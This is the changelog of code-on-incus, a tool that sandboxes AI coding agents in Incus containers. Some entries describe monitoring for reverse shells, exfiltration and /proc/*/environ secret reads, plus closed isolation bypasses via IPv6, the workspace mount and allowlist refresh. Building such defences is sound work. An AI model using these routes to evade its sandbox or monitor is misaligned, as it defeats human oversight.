- [Breaking] **Many CLI flags removed in favor of config/profiles** — `--mount`, `--env`, `--network`, `--ssh-agent`, all `--limit-*`, and others now live in `config.toml`.
- [Breaking] **Project config moved from `.coi.toml` to `.coi/config.toml`** (#251) — only `~/.coi/` and `./.coi/` are scanned now.
- [Breaking] **New `[container]` config section** consolidates image, persistence, storage pool, and build settings (#302).
- [Breaking] **Health check `incus_storage_pool` → `incus_storage_pools`** — now a per-pool map in JSON output.
- [Breaking] **`coi resume` renamed to `coi unfreeze`** — avoids confusion with `coi shell --resume`.

### Features

- [Feature] **Container aliases** — `[container] alias = "myproject"` lets you `coi shell/attach/kill/unfreeze myproject` from any directory (#304).
- [Feature] **Per-profile storage pool** — `[container] storage_pool` routes a project to a specific Incus pool (#302).
- [Feature] **Storage-pool visibility** — `coi list` shows POOL, `coi health` reports per-pool usage, and `coi clean --pools` removes containers in unreferenced pools.
- [Feature] **Guest API disabled by default** (`security.guestapi=false`) — stops containers querying host source paths.
- [Feature] **Profiles** — self-contained profile directories with an embedded built-in `default` and inheritance via `inherits`. Part of #114.
- [Feature] **Read-only mount support** — `readonly = true` on a mount entry shares host dirs without letting the container modify them (#260).
- [Feature] **Self-update command (`coi update`)** — downloads the latest release, verifies its SHA256, and atomically replaces the binary.
- [Feature] **Build configuration in project config** — `[container.build]` defines how to build a custom image so `coi build` builds it automatically (#251).
- [Feature] **Host timezone inheritance** — containers inherit the host timezone by default; configurable via `[timezone]` (`host`/`fixed`/`utc`) (#236).
- [Feature] **Auto-inject sandbox context into AI tool sessions** — `~/SANDBOX_CONTEXT.md` is loaded into each tool's native context. Opt out with `[tool] auto_context = false` (#243).
- [Feature] **Expanded container toolset with mise-managed runtimes** — adds `fd`, `bat`, `tree`, `strace`, `lsof`, `sqlite3`, DB clients, and mise-managed Python/pnpm/TypeScript/tsx.
- [Feature] **SSH agent forwarding** — `[ssh] forward_agent = true` bridges the host `SSH_AUTH_SOCK` into the container.
- [Feature] **Environment variable forwarding** — `forward_env = [...]` reads named host vars at session start without storing them in config.
- [Feature] **TTL-aware DNS refresh for allowlist mode** — re-resolves allowed domains on their actual DNS TTL (60s floor) so rotating CDN/cloud IPs stay reachable.
- [Feature] **Safety guards and version checks** — a privileged-container hard block, security-posture health check, and minimum-version checks for Incus and nftables (#237, #212, #214).
- [Feature] **Image compression flag** — `--compression` on `coi build` / `coi image publish` (thanks @rominf, #233).
- [Feature] **Auto-trust mise config files in the workspace** — no manual `mise trust` needed inside the container (#328).

### Bug Fixes

- [Bug Fix] **Strengthened sandbox context prompt to reduce unnecessary permission requests** — an explicit "Autonomous Operation" section tells the AI it has full autonomy in its sandbox (#308).
- [Bug Fix] **`coi shell` cleanup no longer prints a scary "Failed to save session data" warning when the tool config dir doesn't exist** — a missing directory is treated as benign.
- [Bug Fix] **`coi shell` now runs custom `[container.build]` images as `code`, not root** — the user is probed at runtime instead of matched by image alias.
- [Bug Fix] **`coi shell` no longer truncates long outputs to 2000 lines** — the default image ships `history-limit 50000` (#312).
- [Bug Fix] **Non-existent protected paths are now materialized before mounting** — closes a host-persistence attack via the writable workspace mount.
- [Bug Fix] **CLI no longer dumps usage/help after output on a non-zero exit** (e.g. degraded `coi health`) (#287).
- [Bug Fix] **`coi health` no longer shows negative free space on a fresh Incus pool** — storage unit suffixes (MiB/GiB/…) are normalized (#285).
- [Bug Fix] **Incus bridge outside the firewalld trusted zone is now auto-fixed at runtime** — no more 30s "Waiting for network…" hang with only a copy-paste hint (#220).
- [Bug Fix] **Build-from-source now fails with actionable messages** when the Go toolchain or `libsystemd-dev` is missing (including the `sudo` strips-PATH pitfall).
- [Bug Fix] **Profile operations no longer mutate global config** (pointer aliasing), and profile inheritance now merges `additional_protected_paths` instead of replacing them.
- [Bug Fix] **`attach` now respects the global `--workspace` flag**, and `list`/`info`/`clean`/`persist`/`monitor`/`health` now respect `--profile` (they previously reloaded config and dropped it).
- [Bug Fix] **`coi run` and 62 other call sites now clean up on non-zero exit** — replaced `os.Exit()` with cobra error returns so deferred cleanup runs.
- [Bug Fix] **IPv6 bypass of all network isolation rules closed** — IPv6 is disabled in the container in restricted/allowlist modes.
- [Bug Fix] **Allowlist refresh no longer leaves an unprotected window** — new rules are applied before old ones are removed.
- [Bug Fix] **`StopGraceful` semantics no longer inverted** — a graceful stop is no longer a force-stop; adds a 5s force-stop escalation.
- [Bug Fix] **Dynamic UID mapping for workspace mounts** — `raw.idmap` maps a mismatched host UID to the code user, fixing "Permission denied" on non-1000 hosts and CI (#226).
- [Bug Fix] **IPv4 preferred for Claude CLI install in containers** — avoids IPv6 timeouts/403s (#224).
- [Bug Fix] **Raw-iptables fallback for Docker's FORWARD DROP without firewalld** — fixes a "Waiting for network…" hang when Docker is installed (#83).
- [Bug Fix] **`install.sh` now works correctly under `curl | bash`** — interactive detection and `read` use `/dev/tty` (#215, #222, thanks @dgrant).

### Enhancements

- [Enhancement] **`coi update` restores `cap_linux_immutable` after replacing the binary** (or prints the manual `setcap` command).
- [Enhancement] **`coi profile create` / `edit` / `delete`** — manage profiles from the CLI instead of hand-editing config (#114).
- [Enhancement] **Standardized CLI table output** across `snapshot list`, `image list`, `profile list`, `tmux list`, with `--format text|json` (#141).
- [Enhancement] **`coi monitor` auto-detects the container** from the workspace, with a `--workspace` override (#112).
- [Enhancement] **Expanded env-scanning detection** — catches Python/Node/Ruby/awk env reads and `/proc/*/environ` access via `strings`/`xxd`/`hexdump`.

### Improvements

- [Improvement] **Installer detects active ufw before installing firewalld** — avoids container-networking breakage when both manage netfilter; adds a `ufw_conflict` health check (#281).
- [Improvement] **`-a`/`--all` and `-f`/`--force` short flags** added across the relevant commands.
- [Improvement] **`profile show` renamed to `profile info`** (old verb kept as a hidden alias); new `container info` / `image info` subcommands; `coi images` removed (use `coi image list`).
- [Improvement] **Installer auto-initializes Incus** (`incus admin init --auto`) on fresh installs and quiets its raw command output.
- [Improvement] **Profiles loaded from both `~/.coi/profiles/` and `./.coi/profiles/`** — a name defined in both is a hard error.

## 0.7.0 (2026-03-10)

### Bug Fixes

- [Fix] **opencode session resume in ephemeral mode** — `--continue` now resumes correctly, with the SQLite session DB persisted on the host mount across container recreation (#196). Also fixed opencode session detection (#183), XDG config location (#158), interactive permission mode (#186), and the install URL (#157).
- [Fix] **`coi build --force` works from any directory** — build assets are embedded via `//go:embed` (#176).
- [Bug Fix] **Docker Compose now works inside session containers** — nesting/sysctl-intercept flags are set before first boot on the `coi shell` path, and `ip_unprivileged_port_start` is pre-set to avoid an AppArmor-blocked write (#187).
- [Bug Fix] **Docker works without `sudo` for the `code` user** — the socket is created with group `code` (#134).
- [Bug Fix] **Persistent-session resume reuses the stopped container** instead of creating a fresh one, so system-level changes aren't lost (#190).
- [Bug Fix] **Container user UID/GID remapped for a non-default `code_uid`** — fixes "Permission denied" / "I have no name!" (#166).
- [Bug Fix] **Config merge no longer silently drops boolean settings** — security-critical defaults (`block_private_networks`, `auto_kill_on_critical`, …) survive multi-layer merges (converted to `*bool`).
- [Bug Fix] **`[incus]` config values are now actually applied** to Incus command execution (`project`, `group`, `code_uid`, `code_user`).
- [Bug Fix] **`settings.json` merge preserves the user's `env` section** (deep merge) — no longer drops e.g. AWS Bedrock vars.
- [Bug Fix] **`preserve_workspace_path` honored everywhere** — `coi attach`/`run`/`container exec` and protected-path mounts use the dynamic workspace path, with guards against mounting over system dirs.
- [Bug Fix] **`/tmp` exhaustion no longer hangs agents silently** — `/tmp` is backed by the root disk by default (opt-in RAM tmpfs via `tmpfs_size`), with auto-cleanup of stale files (#135).
- [Bug Fix] **NFT/firewall rule cleanup completed across all termination paths** — `coi shutdown`, `coi container delete`, `coi kill`, and responder auto-kill all clean firewall + NFT-monitoring rules and veth zone bindings, fixing rule accumulation that could hang the system (#119, #130). RFC1918 host traffic is no longer flagged in open mode.
- [Bug Fix] **NFT monitor / security-monitoring output no longer corrupts the TUI or spams alerts** — errors route through `OnError`, threats dedupe in a 30s window, and only pause/kill actions print to stderr.
- [Bug Fix] **Cross-device / symlink handling when saving session data** — `PullDirectory` falls back to recursive copy on `EXDEV` and recreates symlinks (thanks @psaab, #106).

### Features

- [Feature] **Security Monitoring System** — always-on, host-side monitoring detects reverse shells, data exfiltration, secret scanning, and unexpected network connections, escalating log → alert → pause → kill with a JSONL audit log. `coi monitor` shows a live dashboard. Addresses #112.
- [Feature] **nftables-based network monitoring** — kernel-level, tamper-resistant visibility into all container network activity (including short-lived and blocked connections), flagging metadata-endpoint access, suspicious ports, and allowlist violations.
- [Feature] **Large-write and disk-space detection** — flags large filesystem writes (exfil vector) and `/tmp` above 80%.
- [Feature] **opencode support** — opencode is a supported tool (`[tool] name = "opencode"` / `coi shell --tool opencode`), installed in the base image, with permission-bypass config and `--continue` resume (#117).
- [Feature] **Configurable permission mode** — `[tool] permission_mode` toggles `bypass` (default) vs `interactive` (human-in-the-loop), for Claude and opencode.
- [Feature] **Configurable protected paths** — `[security]` `protected_paths` / `additional_protected_paths` / `disable_protection` control the read-only set (defaults: `.git/hooks`, `.git/config`, `.husky`, `.vscode`); symlinks rejected.
- [Feature] **`preserve_workspace_path`** — mount the workspace at its host absolute path instead of `/workspace`, so path-relative session data persists (#108).
- [Feature] **Claude effort-level config** — `[tool.claude] effort_level` prevents interactive prompts in autonomous sessions.
- [Feature] **`coi unfreeze`** — unfreeze a security-paused container (or all frozen Coi containers).
- [Feature] **`--tool` flag for `coi shell`** — override the configured tool for one session.
- [Feature] **New health checks** — Incus storage pool, container connectivity (real in-container DNS/HTTP test), and network restriction (verifies restricted mode actually blocks private IPs) (#102).
- [Feature] **`coi container list` and `-t/--tty` for `coi container exec`** — low-level listing and PTY allocation for programmatic/interactive use (#123, #124).
- [Feature] **Base image adds ripgrep and fzf**.

## 0.6.0 (2026-02-02)

### Bug Fixes

- [Bug Fix] **`settings.json` is now merged, not overwritten** — user config (AWS Bedrock creds, env vars, custom settings) is preserved when sandbox permissions are added (#76).
- [Bug Fix] **`coi list --all` session listing fixed** — the Saved Sessions section always appears, and detection is tool-agnostic via `tool.ConfigDirName()` instead of hardcoded `.claude` (#81).
- [Bug Fix] **Image-build DNS auto-fix broadened** — handles localhost/`127.x.x.x` and missing nameservers, fixing a "Waiting for network…" hang (#83).

### Features

- [Feature] **Resource and time limits** — `[limits]` controls CPU, memory, disk I/O, max processes, and a `max_duration` after which the container is auto-stopped (#71).
- [Feature] **`coi health` command** — verifies dependencies (Incus, permissions, image age, bridge, firewalld, storage, …) with `--format json` and exit codes 0/1/2.
- [Feature] **Firewalld-based network isolation** — replaces OVN/OVS with firewalld FORWARD-chain rules scoped by container IP, working on any standard Incus bridge.
- [Feature] **Automatic Docker/nested-container support** — sets the nesting/syscall-intercept flags so Docker works out of the box.
- [Feature] **Automatic Colima/Lima detection** — disables UID shifting inside those VMs (which handle mapping themselves); manual override via `[incus] disable_shift`.
- [Feature] **AWS Bedrock validation for Colima/Lima** — fails fast with actionable errors when the Bedrock/`.aws` setup is incomplete (#76).
- [Feature] **`coi snapshot`** — create/list/restore/delete container snapshots (optionally stateful) for checkpoint/rollback workflows (#72).
- [Feature] **`coi persist`** — convert running ephemeral containers to persistent (`--all`, `--force`).
- [Feature] **`coi list` shows IPv4 addresses** for running containers (#66).

### Enhancements

- [Enhancement] **Claude CLI now installed via the official native installer** instead of the deprecated npm package; rebuild the base image with `coi build --force` (#82).
- [Enhancement] **macOS/Colima docs and UX** — clearer setup and an open-mode-without-firewalld warning.

## 0.5.2 (2026-01-19)

### Bug Fixes

- [Bug Fix] Fix version mismatch in released binaries - Version 0.5.1 was incorrectly showing as 0.5.0 due to hardcoded version string in source code.

### Enhancements

- [Enhancement] Implement dynamic version injection via ldflags during build - Version is now automatically set from git tags at build time instead of being hardcoded in source code.
- [Enhancement] Add version verification step in GitHub Actions release workflow - Build process now validates that the binary version matches the git tag before creating releases, preventing future version mismatches.
- [Enhancement] Update Makefile to inject version from git tags using `git describe --tags --always --dirty`, with fallback to "dev" for local builds without tags.

### Technical Details

Version injection implementation:
- **Source code**: Changed `Version` from `const` to `var` with default value "dev" in `internal/cli/root.go`
- **Build system**: Added `VERSION` variable and `LDFLAGS` to Makefile for dynamic version injection
- **Release workflow**: Pass `VERSION` environment variable to build step and verify binary version matches expected tag
- **Verification**: Release workflow now extracts version from built binary and compares against git tag, failing build on mismatch

## 0.5.1 (2026-01-17)

### Features

- [Feature] Auto-detect and fix DNS misconfiguration during image build. On Ubuntu systems with systemd-resolved, containers may receive `127.0.0.53` as their DNS server, which doesn't work inside containers; coi now injects public DNS servers (8.8.8.8, 8.8.4.4, 1.1.1.1) to unblock the build.
- [Feature] Built images now include conditional DNS fix that activates only when DNS is misconfigured, ensuring containers work regardless of host Incus network configuration.
- [Feature] Allowlist mode now supports raw IPv4 addresses in addition to domain names. Users can add entries like `8.8.8.8` directly to `allowed_domains` without needing to resolve them.

### Bug Fixes

- [Bug Fix] Suppress spurious "Error: The instance is already stopped" message during successful image builds.
- [Bug Fix] Fix spurious "Error: The instance is already stopped" message during `coi run --persistent` cleanup when the container already stopped itself.
- [Bug Fix] Fix potential race condition in `coi shutdown` where force-kill could attempt to stop a container whose graceful shutdown already completed.

### Documentation

- [Docs] Added Troubleshooting section to README with DNS issues documentation and permanent fix instructions.

### Testing

- [Testing] Added integration test `tests/build/no_spurious_errors.py` to verify no spurious errors appear during successful builds
- [Testing] Added integration test `tests/run/run_persistent_no_spurious_errors.py` to verify no spurious errors during persistent run cleanup
- [Testing] Added integration test `tests/shutdown/shutdown_no_spurious_errors.py` to verify no spurious errors during shutdown with timeout
- [Testing] Added integration test `tests/build/build_dns_autofix.py` to verify DNS auto-fix works during builds with misconfigured DNS
- [Testing] Added unit test `internal/network/resolver_test.go` for raw IPv4 address support in allowlist mode

## 0.5.0 (2026-01-15)

**Major architectural refactoring to support multiple AI coding tools**

This release introduces a comprehensive tool abstraction layer that allows code-on-incus to support multiple AI coding assistants beyond Claude Code. The refactoring was completed in three phases (Phase 1-3) with minimal user-facing changes.

### Breaking Changes

**Session Directory Structure:**
- Old: `~/.coi/sessions/<session-id>/`
- New: `~/.coi/sessions-claude/<session-id>/` (for Claude)
      `~/.coi/sessions-aider/<session-id>/` (for Aider, future)
      etc.

**Migration:** Old sessions in `~/.coi/sessions/` will not be automatically migrated. You can manually move session directories if needed, or start fresh sessions.

### Features

**Phase 1: Tool Abstraction Layer (#18)**
- [Feature] New `tool.Tool` interface for AI coding tool abstraction
- [Feature] `ClaudeTool` implementation with session discovery and command building
- [Feature] Tool registry system for registering and retrieving tools
- [Feature] Config-based tool selection via `tool.name` configuration option

**Phase 2: Runtime Integration (#19)**
- [Feature] Tool abstraction wired throughout runtime (shell, setup, cleanup)
- [Feature] Tool-specific configuration directory handling (e.g., `.claude`, `.aider`)
- [Feature] Tool-specific sandbox settings injection
- [Feature] Support for both config-based and ENV-based tool authentication

**Phase 3: Tool-Specific Session Directories (#20)**
- [Feature] Separate session directories per tool (`sessions-claude`, `sessions-aider`)
- [Feature] Session isolation between different AI tools
- [Feature] Extensible architecture for adding new tools without affecting existing sessions

### Configuration

New `tool` configuration section:
```toml
[tool]
name = "claude"          # AI coding tool to use (currently supports: claude)
# binary = "claude"      # Optional: override binary name
```

### Code Quality & Testing

- [Enhancement] Added golangci-lint to CI with essential linters
- [Enhancement] Added race detector to Go unit tests (`-race` flag)
- [Enhancement] Added test coverage reporting (local, no third-party uploads)
- [Enhancement] Auto-formatted entire codebase with gofmt/gofumpt
- [Enhancement] Removed unused code and functions

### Documentation

- [Documentation] Updated README from "claude-on-incus" to "code-on-incus"
- [Documentation] Rebranded to emphasize multi-tool support
- [Documentation] Added "Supported AI Coding Tools" section
- [Documentation] Updated all CLI help text to be tool-agnostic
- [Documentation] Noted Claude Code as default tool with extensibility for others

### Technical Details

**Tool Interface:**
```go
type Tool interface {
    Name() string                  // "claude", "aider", "cursor"
    Binary() string                // binary name to execute
    ConfigDirName() string         // config directory (e.g., ".claude")
    SessionsDirName() string       // sessions directory name
    BuildCommand(...) []string     // build CLI command
    DiscoverSessionID(...) string  // find session ID from state
    GetSandboxSettings() map[string]interface{}  // sandbox settings
}
```

### New Files
- `internal/tool/tool.go` - Tool abstraction interface and Claude implementation
- `internal/tool/registry.go` - Tool registry for factory pattern
- `internal/tool/tool_test.go` - Comprehensive tool abstraction tests
- `internal/session/paths.go` - Tool-specific session directory helpers

### Modified Files
- `internal/cli/shell.go` - Tool-aware session management
- `internal/cli/list.go` - Tool-specific session listing
- `internal/cli/info.go` - Tool-specific session info
- `internal/cli/clean.go` - Tool-specific session cleanup
- `internal/cli/root.go` - Updated CLI descriptions to be tool-agnostic
- `internal/cli/attach.go` - Generic "AI coding session" terminology
- `internal/cli/build.go` - Multi-tool support noted
- `internal/cli/tmux.go` - Generic session references
- `internal/session/setup.go` - Tool-aware setup logic
- `internal/session/cleanup.go` - Tool-aware cleanup logic
- `internal/config/config.go` - Added ToolConfig section
- `.golangci.yml` - Comprehensive linter configuration
- `.github/workflows/ci.yml` - Added golangci-lint, race detector, coverage
- `README.md` - Rebranded to emphasize multi-tool support

### Future Tool Support

The architecture now supports adding new AI coding tools with minimal changes:
1. Implement the `Tool` interface
2. Register in `tool/registry.go`
3. Tool-specific sessions automatically isolated

Example tools that can be added:
- Aider - AI pair programming assistant
- Cursor - AI-first code editor
- Any CLI-based AI coding assistant

## 0.4.0 (2026-01-14)

Add comprehensive network isolation with domain allowlisting and IP-based filtering, enabling high-security environments where containers can only communicate with approved domains.

### Features
- [Feature] Domain allowlisting mode - Restrict container network access to only approved domains
- [Feature] DNS resolution with automatic IP refresh (every 30 minutes by default)
- [Feature] IP caching for DNS failure resilience and container restarts
- [Feature] Background goroutine for periodic IP refresh without container restart
- [Feature] Per-profile domain allowlists for different security contexts

### Enhancements
- [Enhancement] New `allowlist` network mode alongside existing `restricted` and `open` modes
- [Enhancement] Always block RFC1918 private networks in allowlist mode
- [Enhancement] Persistent IP cache at `~/.coi/network-cache/<container>.json`
- [Enhancement] Graceful DNS failure handling with last-known-good IPs
- [Enhancement] Comprehensive logging for DNS resolution and IP refresh operations
- [Enhancement] Dynamic ACL recreation for IP updates without container restart

### Configuration
- `network.mode = "allowlist"` - Enable domain allowlisting
- `network.allowed_domains = ["github.com", "api.anthropic.com"]` - List of allowed domains
- `network.refresh_interval_minutes = 30` - IP refresh interval (default: 30, 0 to disable)

### Documentation
- [Documentation] Updated README.md with network isolation modes and configuration
- [Documentation] Added DNS failure handling and IP refresh behavior explanations
- [Documentation] Documented security limitations and best practices
- [Documentation] Simplified networking documentation for better accessibility

### Technical Details
Allowlist implementation:
- **DNS Resolution**: Resolves domains to IPv4 addresses on container start
- **ACL Structure**: Default-deny with explicit allow rules for resolved IPs
- **IP Refresh**: Background goroutine checks for IP changes every 30 minutes
- **Cache Format**: JSON file with domain-to-IPs mapping and last update timestamp
- **Graceful Degradation**: Uses cached IPs on DNS failures, only fails if no IPs ever resolved
- **ACL Update**: Full ACL recreation (delete + create + reapply) for IP changes (~100ms network interruption)

### New Files
- `internal/network/cache.go` - IP cache persistence manager
- `internal/network/resolver.go` - DNS resolver with caching and fallback
- `tests/network/test_allowlist.py` - Integration test framework for allowlist mode

### Modified Files
- `internal/config/config.go` - Added `AllowedDomains`, `RefreshIntervalMinutes`, `NetworkModeAllowlist`
- `internal/network/acl.go` - Added `CreateAllowlist()`, `buildAllowlistRules()`, `RecreateWithNewIPs()`
- `internal/network/manager.go` - Added `setupAllowlist()`, `startRefresher()`, `stopRefresher()`, `refreshAllowedIPs()`
- `README.md` - Added network isolation section with all three modes
- `.github/workflows/ci.yml` - Increased storage pool from 5GiB to 15GiB
- `tests/meta/installation_smoke_test.py` - Added retry logic for transient network issues

## 0.3.2 (2026-01-14)

Add network isolation to prevent containers from accessing local/internal networks while allowing full internet access for development workflows.

### Features
- [Feature] Network isolation - Block container access to private networks (RFC1918) and cloud metadata endpoints by default
- [Feature] `--network` flag to control network mode: `restricted` (default) or `open`
- [Feature] Dynamic gateway discovery in tests to work on any network configuration
- [Feature] Comprehensive network isolation test suite (6 tests covering restricted/open modes)

### Bug Fixes
- [Fix] Dummy image build - Fix `buildCustom()` to push dummy file to container, enabling test image builds
- [Fix] Incus ACL configuration - Add explicit `egress action=allow` rule to prevent default deny behavior

### Enhancements
- [Enhancement] Network documentation - Add comprehensive `NETWORK.md` with security model, configuration, and testing guide
- [Enhancement] Two-step ACL application - Use `device override` followed by `device set` for proper ACL attachment
- [Enhancement] Integration tests use backgrounded containers for consistency and reliability
- [Enhancement] README updated with network isolation section and security information

### Technical Details
Network isolation implementation:
- **Restricted mode (default)**: Blocks RFC1918 ranges (10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16) and cloud metadata (169.254.0.0/16), allows all public internet
- **Open mode**: No restrictions (previous behavior)
- **Implementation**: Incus network ACLs applied at container network interface level
- **Tests**: 6 integration tests validate blocking private networks, metadata endpoints, and local gateway while allowing internet access

## 0.3.1 (2026-01-13)

Re-release of 0.3.0 with proper GitHub release automation.

## 0.3.0 (2026-01-13)

Add machine-readable output formats to enable programmatic integration with claude_yard Ruby project.

### Features
- [Feature] Add `--format=json` flag to `coi list` command for machine-readable output
- [Feature] Add `--format=raw` flag to `coi container exec --capture` for raw stdout output (exit code via $?)

### Bug Fixes
- [Fix] Power management permissions - Add wrapper scripts for shutdown/poweroff/reboot commands to work without sudo prefix (uses passwordless sudo internally)

### Enhancements
- [Enhancement] Enable programmatic integration between coi and claude_yard projects
- [Enhancement] Add 5 integration tests for new output formats (3 for list, 2 for exec)
- [Enhancement] Add integration test for power management commands without sudo
- [Enhancement] Update README with --format flag documentation and examples
- [Enhancement] Normalize all "fake-claude" references to "dummy" throughout codebase (tests, docs, scripts)
- [Enhancement] Remove FAQ.md - content no longer relevant after refactoring

## 0.2.0 (2026-01-03)

Major internal refactoring to make coi CLI-agnostic (zero breaking changes). Enables future support for tools beyond Claude Code (e.g., Aider, Cursor). Includes bug fixes for persistent containers, slot allocation, and CI improvements.

### Features
- [Feature] Add `shutdown` command for graceful container shutdown (separate from `kill`)
- [Feature] Add `attach` command to attach to running sessions
- [Feature] Add `images` command to list available Incus images
- [Feature] Add `version` command for displaying version information
- [Feature] Add GitHub Actions workflow for automated releases with pre-built binaries
- [Feature] Add automatic `~/.claude` config mounting (enabled by default)
- [Feature] Add CHANGELOG.md for version history tracking
- [Feature] Add one-shot installer script (`install.sh`)

### Refactoring (Internal API - Non-Breaking)
- [Refactor] Rename functions: `runClaude()` → `runCLI()`, `runClaudeInTmux()` → `runCLIInTmux()`, `GetClaudeSessionID()` → `GetCLISessionID()`, `setupClaudeConfig()` → `setupCLIConfig()`
- [Refactor] Rename variables: `claudeBinary` → `cliBinary`, `claudeCmd` → `cliCmd`, `claudeDir` → `stateDir`, `claudePath` → `statePath`, `claudeJsonPath` → `stateConfigPath`
- [Refactor] Rename struct fields: `ClaudeConfigPath` → `CLIConfigPath`
- [Refactor] Rename test infrastructure: "fake-claude" → "dummy", `COI_USE_TEST_CLAUDE` → `COI_USE_DUMMY`
- [Refactor] Update all internal documentation to use generic "CLI tool" terminology

### Bug Fixes
- [Fix] Persistent container filesystem persistence - Files now survive container stop/start
- [Fix] Resume flag inheritance - `--resume` properly inherits persistent/privileged flags from session metadata
- [Fix] Slot allocator race condition - Improved slot allocation logic to prevent conflicts
- [Fix] Environment variable passing in `run` command - Variables now properly passed to containers
- [Fix] Attach command container detection - Improved reliability of attach operations
- [Fix] CI networking issues - Better timeout handling (180s) and diagnostics for slower environments
- [Fix] Test suite stability - Various fixes to make tests more reliable and deterministic
- [Fix] Persistent container indicator in `coi list` - Shows "(persistent)" label correctly
- [Fix] CI cache key updated to use `testdata/dummy/**` pattern
- [Fix] Documentation inconsistencies between README and actual implementation
- [Fix] **Tmux server persistence in CI** - Explicitly start tmux server before session operations; ensures sessions work in CI and new containers
- [Fix] **Test isolation for parallel execution** - Fixed auto_attach_single_session test to use --slot flag, preventing conflicts when other sessions are running

### Enhancements
- [Enhancement] Update image builder to use `dummy` instead of `test-claude`
- [Enhancement] Improve CI networking with HTTP/HTTPS fallback tests
- [Enhancement] Add backwards-compatible test fixtures (`fake_claude_path` → `dummy_path`)
- [Enhancement] Update dummy script with generic terminology and documentation
- [Enhancement] Improve README with complete command documentation (attach, images, version, shutdown)
- [Enhancement] Update configuration examples with `mount_claude_config` option
- [Enhancement] Document `--storage` flag in README
- [Enhancement] Add refactoring documentation (CLAUDE_REFERENCES_ANALYSIS.md, REFACTORING_SUMMARY.md, REFACTORING_PHASE2.md)
- [Enhancement] Add "See Also" section in README with links to documentation
- [Enhancement] **Tmux architecture** - Sessions created detached then attached separately; tmux server explicitly started before operations for reliability
- [Enhancement] **Python linting with ruff** - Added ruff linter (Python equivalent of rubocop) to CI, auto-fixed 68 issues, formatted 166 test files for consistency
- [Enhancement] **CI tests now run all attach tests** - Removed skipif decorators after fixing tmux persistence, all tests pass in CI

### Changes
- [Change] Rename images from `claudeyard-*` to `coi-*` for consistency
- [Change] **Session creation pattern** - Changed from `tmux new-session` (single command) to `tmux new-session -d` + `tmux attach` (two-step pattern) for better detach/reattach support

## 0.1.0 (2025-12-11)

Initial release of claude-on-incus (coi) - Run Claude Code in isolated Incus containers.

### Core Features

- [Feature] Multi-slot support for running parallel Claude sessions on same workspace
- [Feature] Session persistence with `.claude` directory restoration
- [Feature] Persistent container mode to keep containers alive between sessions
- [Feature] Workspace isolation with automatic mounting
- [Feature] TOML-based configuration system with profile support
- [Feature] Automatic UID mapping for correct file permissions (no permission hell)
- [Feature] Environment variable passing to containers
- [Feature] Persistent storage mounting across sessions

### CLI Commands

- [Feature] `shell` command - Interactive Claude sessions with full resume support
- [Feature] `run` command - Execute commands in ephemeral containers
- [Feature] `build` command - Build sandbox and privileged Incus images
- [Feature] `list` command - List active containers and saved sessions
- [Feature] `info` command - Show detailed session information
- [Feature] `clean` command - Clean up stopped containers and old sessions
- [Feature] `tmux` command - Tmux integration for background processes

### Container Images

- [Feature] Sandbox image (`coi-sandbox`) - Ubuntu 22.04 + Docker + Node.js + Claude CLI + tmux
- [Feature] Privileged image (`coi-privileged`) - Sandbox + GitHub CLI + SSH + Git config
- [Feature] Automatic container lifecycle management (ephemeral vs persistent)

### Configuration

- [Feature] Configuration hierarchy: built-in defaults → system → user → project → env vars → CLI flags
- [Feature] Named profiles with environment override support
- [Feature] Project-specific configuration (`.claude-on-incus.toml`)
- [Feature] User configuration (`~/.config/claude-on-incus/config.toml`)

### Session Management

- [Feature] Automatic session saving on exit
- [Feature] Resume from previous sessions with `--resume` flag
- [Feature] Session auto-detection (resume latest session for workspace)
- [Feature] Graceful Ctrl+C handling with cleanup
- [Feature] Session metadata tracking (workspace, slot, timestamp, flags)

### Testing

- [Feature] Comprehensive integration test suite (3,900+ lines)
- [Feature] CLI command tests for all commands
- [Feature] Feature scenario tests for workflows
- [Feature] Error handling tests for edge cases

### Documentation

- [Feature] Comprehensive README with Quick Start guide
- [Feature] Why Incus vs Docker comparison section
- [Feature] Architecture diagrams and explanations
- [Feature] Configuration examples and hierarchy documentation
- [Feature] Persistent mode guide (`PERSISTENT_MODE.md`)
- [Feature] Integration testing documentation (`INTE.md`)
